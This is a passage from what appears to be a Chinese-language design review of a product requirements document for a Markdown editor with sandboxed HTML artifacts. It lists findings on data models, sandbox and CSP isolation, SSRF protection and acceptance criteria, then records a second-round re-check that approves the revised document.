  1. **双真相源与 GC 协同盲区**：`NodeRevision` 同时冗余 `referenced_blob_ids: ULID[]`，而 `NodeAssetRef` 亦记录 `(node_id, revision, blob_id)`，未声明哪一份为唯一事实源（SSOT）；此外，第 5.4 节未明确 `ArtifactFileEntry` 是否由 GC 扫描器直接作为保护根纳入 `R1/R2`，也未说明当 `PRD-01` 后台压缩历史草稿 `NodeRevision` 时如何同步清理或保留 `NodeAssetRef`，以及如何保护 `PRD-00` 定义的固定版本分享（`pinned_revision`）。
  2. **验收标准可测性缺口**：`AC-16` 含“全屏无残影流畅退出”主观表述；`AC-05` 缺少测试环境与 `> 2,500` 块场景定义；第 10 节完全遗漏跨空间移动媒体/产物保全、跨 HTML 产物同源横向隔离验证、单节点公开分享阻断未授权内嵌 HTML 产物、外链图片拉取 SSRF 拦截与离线断网恢复冲突合并 5 项核心验收用例。
- **最小修复方案**：
  1. 确定 `NodeAssetRef`（Markdown/Frontmatter 引用）+ `ArtifactFileEntry`（HTML 产物包文件引用）为 GC 保护集合的唯一事实源，移除 `NodeRevision.referenced_blob_ids` 冗余字段；明确 `R2` 保护集合同时覆盖所有存续 `NodeRevision` 与所有活跃/固定版本 `PublicShare` 引用的 `bundle_id` / `revision`，并规定仅当历史草稿修订在后台压缩被正式删除时才解除其独占 `NodeAssetRef`。
  2. 将 `AC-16` 改写为可自动化断言（“按 `Esc` 后退出全屏，焦点准确归还触发按钮且文档滚动位置偏移为 `0px`”），补齐上述 5 项缺失的 Given/When/Then 量化验收标准。

---

### 低严重级别（Low — 建议优化）

#### `L-01` `38px` 紧凑文档工具栏单行控件密度过高且缺少溢出折叠优先级规范
- **章节定位**：第 1.2 节（L35）、第 4.3 节（L170–L177）
- **触发条件与后果**：当桌面视口宽 `1280px` 且同时展开 `248px` 文档树与 `288px` 右侧面板时，主画布仅余 `660px`；将面包屑、类型徽标、生命周期胶囊、三模切换器、8+ 个格式按钮、修订状态、保存、分享与面板开关全部塞入单行 `38px` 工具栏且禁止折行，必然造成横向裁剪或重叠。
- **最小修复方案**：明确 `38px` 工具栏各区优先级与窄画布折叠规则（例如默认仅保留面包屑、三模切换器、保存/状态、分享与面板开关，高频格式操作优先由选区浮动栏与 `/` 斜杠命令承载，或在宽画布 `≥ 960px` 时按需展开精简格式按钮，低于阈值自动收入 `更多格式` 菜单）。

#### `L-02` 模块名称“双模”与正文“三模”表述及产物入口双字段缺乏约束说明
- **章节定位**：第 1 节标题与第 1.1 节（L1、L19）、第 2.1 节（L53–L54）
- **触发条件与后果**：标题称“双模编辑器”，正文统一称“三模无损 Markdown 编辑器”（`Edit | Split | Source`），易引起术语困惑；`HtmlArtifactBundle.entry_path` 与 `ArtifactFileEntry.is_entry` 双处记录入口文件，未声明唯一性不变式。
- **最小修复方案**：在第 1.1 节首段说明“双模编辑内核（富文本模型 + 源码模型）驱动三种平等视图（`Edit | Split | Source`）”；移除 `ArtifactFileEntry.is_entry` 冗余布尔列或补充数据库部分唯一索引约束并确保与 `entry_path` 一致。

#### `L-03` 首次出现英文术语格式细节与外部平台举例泛化
- **章节定位**：第 3.2 节（L127、L130）、第 4.4 节（L186）、第 5.2–5.3 节（L227、L233）、第 8 节（L506）、第 9 节（L521）
- **触发条件与后果**：`PWA`、`Magic Bytes`、`EXIF`、`OOM`、`Info String`、`Zip Slip` 首次出现未统一采用“中文（English）”格式；第 3.2 节 L130 提及特定外部代码托管平台名称。
- **最小修复方案**：补齐首次出现英文概念的中文全称对照；将 L130“在 GitHub 或纯文本阅读器下”调整为“在通用 GFM 渲染器或纯文本阅读器下”。

---

## 4. 跨模块一致性核查表

| 核查维度 | `PRD-02` 现行定义 | 关联模块定义 | 一致性判定 | 收敛要求 |
| :--- | :--- | :--- | :---: | :--- |
| **`Node` 核心字段与类型枚举** | `node_kind: "markdown" \| "html_artifact"`、`revision`、`markdown_body`、`content_sha256`（§2.1） | `PRD-00`/`01`：`kind`、`current_revision`、`content_body`、`content_hash`；`PRD-03`：`node_kind` 含 `note_card`；`PRD-04`/`06`：`node_type` | **冲突（高）** | 全系列 PRD 统一采用单一规范字段名（建议以 `PRD-00`/`01` 为准）并明确 `L0` 仅含 `markdown` 与 `html_artifact`。 |
| **文档更新 API 与乐观锁错误体** | `PUT /api/v1/nodes/{node_id}/content`、`base_revision`、扁平错误体 `{"error": "revision_conflict"}`（§7.1） | `PRD-01`：`PUT /api/v1/nodes/{id}`、`expected_revision`、结构化 `{"error": {"code": "ERR_REVISION_CONFLICT", "details": ...}}`；`PRD-00`：`REVISION_CONFLICT` | **冲突（高）** | 统一端点路径、乐观锁字段名（`expected_revision`）与标准结构化错误信封。 |
| **`NodeRevision` 不可变性与压缩** | 写路径按 `5 min` 窗口折叠归并 `autosave` 记录；最大自动保存间隔 `10s`（§4.4） | `PRD-00` §3.2 / `PRD-01` §6.3.2：严格只追加不可变（禁 `UPDATE`）；后台仅压缩 `>7 天` 非检查点草稿（`30 min` 窗口）；最大间隔 `15s` | **冲突（高）** | 删除写路径原地折叠，完全对齐 `PRD-01` 只追加不可变契约与后台压缩窗口。 |
| **资产引用路径与寻址键** | 正文 `assets/<sha256_16>-<safe_filename>.<ext>`，宣称导出免重写；运行时 `/media/by-ref/{sha256_16}/{safe_filename}`（§5.1） | `PRD-06` §3.2.3：`<space_slug>/assets/<sha256_prefix_2>/<sha256>.<ext>` 且按层级深度重写相对路径；`PRD-05` §4.1：`/s/{key}/assets/{asset_id}/{filename}` | **冲突（高）** | 统一资产主键（完整 `sha256` 或 `asset_id`）及工作区逻辑路径 ↔ 导出相对路径转换规则。 |
| **HTML 产物 `csp_profile` 与沙箱属性** | `strict_offline \| allow_https_media`；`connect-src 'self' data: blob:`；多文件开启 `allow-same-origin allow-forms`（§6.3） | `PRD-00` §4.4 / `PRD-05` §5.2：`connect-src 'none'`、`sandbox="allow-scripts allow-downloads"`；`PRD-04` §2.4：`strict_self \| sandbox_scripts` | **冲突（高）** | 统一 `csp_profile` 枚举、按子域隔离级别绑定 `allow-same-origin` 与 `connect-src`，公开分享强制收敛。 |
| **HTML 产物包上传限额** | `50 MiB` 压缩 / `150 MiB` 解压 / `500` 文件 / 最大深度 `10`（§6.2） | `PRD-04` §2.4：`10 MiB`（可配 `16 MiB`）/ `100` 文件；`PRD-05` §5.4：最大深度 `16` | **冲突（中）** | 统一目录最大深度（如统一 `10` 或 `16`），显式区分 HTTP Multipart 与 MCP JSON 通道体积上限。 |
| **公开分享撤销与缓存头** | 允许“极短校验缓存或 `Cache-Control: no-store`”；引用未定义 `share_revocation_epoch`（§6.4 / `SEC-08`） | `PRD-00` §4.5 / `PRD-05` §4.4 & §5.2：强制 `Cache-Control: no-store, private, max-age=0`，即时 `HTTP 410 Gone` | **冲突（高）** | 公开分享及关联产物端点强制 `no-store`，改用实时状态核验删除虚构字段。 |
| **HTML 产物 `38px` 工具栏模式** | 单文件 `Preview \| Split \| Source`，多文件 `Preview \| Files & Source`（§4.3 / §6.1） | `PRD-00` §5.2：`Preview \| Source` | **轻度偏移（低）** | 在 `PRD-00` 与 `PRD-02` 间统一单文件/多文件产物工具栏视图标签。 |
| **递归文档树与正交生命周期** | 任意 Markdown / HTML 产物互为父子；纯文档零生命周期字段（§1.1 / §6.1） | `PRD-00` / `PRD-01` / `PRD-03`：完全一致（除 `PRD-03` 出现 `note_card` 需统一） | **基本一致** | 与 `PRD-03` 确认 `note_card` 是否收敛为 `markdown` 节点。 |
| **Shift Left `L0–L2` 开源纯净度** | 全文无任何私有基础设施、个人域名或闭源格式耦合 | `PRD-00` §1.2：100% 通用开源核心 | **一致（通过）** | 仅建议泛化第 3.2 节对特定外部代码托管平台的举例。 |

---

## 5. 必改项清单（Must-Fix Checklist）

在进入下一轮复审或架构细化前，必须完成以下全部高、中严重级别修正：

1. **[H-01]** 重构第 6.3 节沙箱源隔离方案：引入每产物会话独立子域作为 `allow-same-origin` + `connect-src 'self'` 的强制前提，单域名场景强制不透明源（无 `allow-same-origin`、`connect-src 'none'`），移除 `allow_https_media` 对远程 `script-src https:` 的放行并诚实修正外泄威胁声明。
2. **[H-02]** 补齐跨空间移动节点时的 `MediaBlob` / `NodeAssetRef` / `HtmlArtifactBundle` / `NodeRevision` 原子迁移与 GC 保护契约；统一资产寻址键与 `PRD-05`/`PRD-06` 相对路径导出映射，修正“无需路径重写”的失实表述并对齐 `_bundle/` 子文档防冲突布局。
3. **[H-03]** 明确单节点公开分享对内嵌 `![[artifact_ULID]]` 默认封闭（Fail-Closed）策略；取消分享产物短时校验缓存，强制 `Cache-Control: no-store, private, max-age=0` 及每次请求的实时撤销/策略核验。
4. **[H-04]** 删除自动保存 5 分钟原地折叠逻辑，回归严格只追加不可变 `NodeRevision` 契约；全面对齐 `PRD-00`/`01`/`04`/`05` 的 `Node` 字段名、更新 API 端点、`expected_revision`、结构化错误码与 `csp_profile` 枚举。
5. **[H-05]** 消除 `EC-01` 换行符规范化与 `AC-01` 字节级无损的逻辑矛盾，补齐 Dirty-Node 跨块/跨容器重序列化边界、引用式链接保留规则以及 `Source → Edit` 非法语法预检与非破坏性兜底状态机。
6. **[M-01]** 修复 Preflight 与 GC `deleting` 状态的并发丢数竞态，并统一 `strip_exif=true` 下的哈希去重口径。
7. **[M-02]** 明确离线 IndexedDB 草稿的安全边界与登出清理机制，补齐多端 SSE 热更新与中文输入法组合态（IME Composition）冲突处理。
8. **[M-03]** 在第 9 节补齐富文本粘贴外链图片本地化拉取的完整 SSRF 防护与配额约束，并将 ZIP 危险文件处理收敛为严格的静态前端资产扩展名白名单拒绝策略。
9. **[M-04]** 收敛 M1 多文件 HTML 产物包在线编辑范围并补齐缺失的更新/安全配置 API，统一 `EC-07` 与第 6.2 节多入口 HTML 的两阶段暂存选择契约。
10. **[M-05]** 消除 `NodeAssetRef` 与 `referenced_blob_ids` 双真相源，补全 GC 对 `ArtifactFileEntry` 与公开分享快照的保护边界，将第 10 节验收标准去主观化并补齐 5 项缺失的红线验收用例。

---

## 二轮独立复核与放行结论（Round 2 Re-Verification）

### 复核方式与范围

本轮复核直接从磁盘逐行重读修订后的 [`02-dual-mode-editor-and-artifacts.md`](../../prd/02-dual-mode-editor-and-artifacts.md)（全量 710 行）并执行关键词回归扫描，逐条核验首轮评审的全部 **5 项高严重级别（`H-01`–`H-05`）**、**5 项中严重级别（`M-01`–`M-05`）**与 **3 项低严重级别（`L-01`–`L-03`）**问题，同时检查是否引入新的安全缺口、状态机回归或开源纯净度污染。

### 逐项处置核查表

| 编号 | 严重级别 | 复核状态 | 磁盘核实证据（修订版 `PRD-02`） |
| :--- | :---: | :---: | :--- |
| **`H-01`** | High | **已关闭** | 第 6.3 节已确立互斥双轨源隔离：轨道 A 强制每产物会话唯一随机临时子域（禁 Service Worker），仅在此唯一源内允许工作区多文件包开启 `allow-same-origin` 与 `connect-src 'self' data: blob:`；轨道 B（单域名 / `Profile A`）与公开分享网关强制不透明 `null` 源、`sandbox="allow-scripts allow-downloads"` 与 `connect-src 'none'`；已全面移除 `allow-forms`；`csp_profile` 统一为 `strict_offline` / `strict_offline_no_eval` / `allow_https_static_media`（含 `PRD-04` 显式映射），永久禁放行远程 `script-src https:`，对 `allow_https_static_media` 诚实声明 URL 旁路外泄风险并叠加空间策略、单产物二次确认、常驻警示徽标与公开分享强制降级；配套 `AC-15`、`AC-19`、`SEC-02`/`SEC-03`。 |
| **`H-02`** | High | **已关闭** | 新增第 5.5 节「跨空间移动节点的媒体与 HTML 产物包原子迁移契约」，在双空间字典序顾问锁事务内完成目标空间 `MediaBlob` 幂等物化（独立版本化 `storage_key = blobs/{space_id}/{sha256}/{blob_id}`）及当前/历史 `NodeAssetRef`、`HtmlArtifactBundle`、`ArtifactFileEntry`、`NodeRevision` 原子重绑定；第 5.1 节已移除 16 位哈希截断（全篇零残留）与失实的“免路径重写”声明，统一逻辑路径为 `assets/<sha256_prefix_2>/<sha256>.<ext>` 并明确三通道（工作区按完整哈希 / 公开分享按 `asset_id` / 可读镜像按目录深度重写）映射；`EC-09` 与 `AC-17`/`AC-18` 对齐 `PRD-06` 的 `<slug>/_bundle/` 隔离布局。 |
| **`H-03`** | High | **已关闭** | 第 6.1 节、第 6.4 节与 `SEC-08` 明确单节点公开分享对正文内嵌 `![[artifact_ULID]]` 默认封闭（Fail-Closed，不签发令牌、不泄露标题），仅经显式授权清单（`included_embedded_node_ids`）或子树分享授权方可渲染；已彻底删除“极短校验缓存”与虚构的 `share_revocation_epoch` 字段（扫描确认零残留）；第 5.3 节与第 6.4 节完成工作区与公开分享缓存头分流，公开分享及沙箱端点一律强制 `Cache-Control: no-store, private, max-age=0`，每次请求实时校验分享状态、过期时间、空间策略与节点存活/归属，即时返回 `HTTP 410 Gone`；配套 `AC-16`、`AC-20`。 |
| **`H-04`** | High | **已关闭** | 第 2.1 节与第 4.4 节已删除写路径 5 分钟原地折叠逻辑，回归严格只追加不可变 `NodeRevision`（禁内容 `UPDATE`、Max-Wait 统一为 `15s`、后台仅对超过 `7 天` 非检查点且未受分享锁定的草稿按 `30 分钟` 窗口压缩）；`Node` 字段（`kind`、`current_revision`、`content_body`、`content_hash`，明确 `L0` 仅含 `markdown` 与 `html_artifact`）、统一更新接口（`PUT /api/v1/nodes/{id}` + `expected_revision`）、标准结构化冲突响应（`ERR_REVISION_CONFLICT`）均与 `PRD-00`/`PRD-01` 对齐；第 6.2 节统一最大目录深度 `16` 级 / `≤ 512` 字节并显式对照 HTTP Multipart 与 MCP JSON 通道限额；配套 `AC-08`。 |
| **`H-05`** | High | **已关闭** | 第 3.2 节与 `EC-01` 明确 `LF` 入库规范化边界，消除了与 `AC-01` 字节级零差异的内部矛盾；补充顶级 AST 块最小替换单元、跨块选区/跨容器拖拽连续脏区间合并及引用式链接/脚注不可破坏定义段规则；第 3.1 节状态机与 `EC-11` 新增 `SyntaxPreflight → EditWithFallback` 流程，拦截未闭合 Frontmatter / 围栏 / 受损表格并封装为只读透传保护块，不吞并后续段落、不置脏；配套 `AC-01`、`AC-02`、`AC-06`。 |
| **`M-01`** | Medium | **已关闭** | 第 2.1 节与第 5.2 节对非 `deleting` 对象建立部分唯一索引并采用版本化 `storage_key`，Preflight 排除 `deleting` 并在同一事务原子复活 `unreferenced`（刷新 `grace_until = NOW() + 24h`）；明确 `strip_exif=true` 位图跳过客户端预检直接流式上传，由服务端剥离 EXIF 后按权威 `SHA-256` 幂等去重；配套 `EC-08`、`AC-10`、`AC-21`。 |
| **`M-02`** | Medium | **已关闭** | 第 4.4 节已移除无密钥伪加密表述，明确按 `(user_id, space_id, node_id)` 隔离 `IndexedDB` 离线草稿并在同步成功、登出、`401` 或切号时强制事务清理，为 `strict_private` 提供 `disable_offline_local_drafts` 开关；补齐 SSE `node.revision_committed` 与 `BroadcastChannel` 热更新及 `isComposing` 输入法组合态保护；配套 `EC-03`、`AC-22`。 |
| **`M-03`** | Medium | **已关闭** | 第 9 节新增 `SEC-09`，复用 `PRD-05` §6.2 SSRF 阻断网段与 DNS 复检 Pin-IP 防重绑定机制，限定 `http/https`、最多 `2` 跳重定向、单图超时 `10s`、`20 MiB` 流式截断、Magic Bytes 位图校验、单次上限 `20` 张且并发 `≤ 3`；第 6.2 节消除危险文件模糊二选一，收敛为静态前端资产白名单整包拒绝（`422 ERR_ARTIFACT_DISALLOWED_FILE_TYPE`）；配套 `AC-14`、`AC-21`。 |
| **`M-04`** | Medium | **已关闭** | 第 6.1 节与第 6.4 节将 M1 多文件包收敛为只读文件树/源码检视 + 全量替换上传（复用未改动 `MediaBlob`）+ `.zip` 下载；第 7.3 节补齐 `PUT /api/v1/nodes/{id}/artifact`、`GET .../artifact/files`、`GET .../artifact/files/content` 与带审计日志的 `PATCH .../artifact/security`；统一第 6.2 节与 `EC-07` 的两阶段入口选择契约（`422 ERR_ARTIFACT_AMBIGUOUS_ENTRY` + `staging_upload_id` TTL `10 min`，免重传 ZIP）；配套 `AC-13`、`AC-16`。 |
| **`M-05`** | Medium | **已关闭** | 已移除 `NodeRevision.referenced_blob_ids`（全篇零残留），确立 `NodeAssetRef` + `ArtifactFileEntry` 为 GC 引用根唯一事实来源并在第 5.4 节完整定义 `R1..R5`（覆盖历史修订压缩同步清理与固定版本公开分享锁定）；`AC-16` 已量化（焦点回归、滚动偏移 `0px`），`AC-05` 覆盖 `> 200 KiB` 与 `> 2,500` 块双阈值，补齐 `AC-06` 及 `AC-18`–`AC-22`。 |
| **`L-01`–`L-03`** | Low | **已关闭** | 第 4.3 节明确 `38px` 工具栏 `< 960px` 窄画布溢出折叠优先级；第 1.1 节澄清双模内核驱动三视图；已移除 `ArtifactFileEntry.is_entry` 冗余列；首次出现英文术语规范补全且已泛化外部渲染器举例。 |

### 回归检查与非阻塞协同提示

1. **开源纯净度与回归扫描**：重扫修订版全文确认零私有环境信息泄露、零禁用字样残留、零历史缺陷字段（`sha256_16`、`share_revocation_epoch`、`referenced_blob_ids`、`is_entry`、`极短校验缓存`）残留。
2. **跨模块后续同步备忘（非阻塞，不构成 `PRD-02` 缺陷）**：本版在空间策略与公开分享中引入了两项默认封闭的可选扩展属性（`Space.egress_policy.allow_artifact_external_media` 默认 `false`、`PublicShare.included_embedded_node_ids` 默认空），建议在后续工程规格或 `PRD-01`/`PRD-05` 同步收敛时一并登记对应 JSON Schema 字段，保持全仓字段字典同步。

### 最终放行门禁结论

- **剩余高严重级别问题（`remaining_high`）**：`0`
- **剩余中严重级别问题（`remaining_medium`）**：`0`
- **最终门禁状态**：**`APPROVED`（通过放行）**
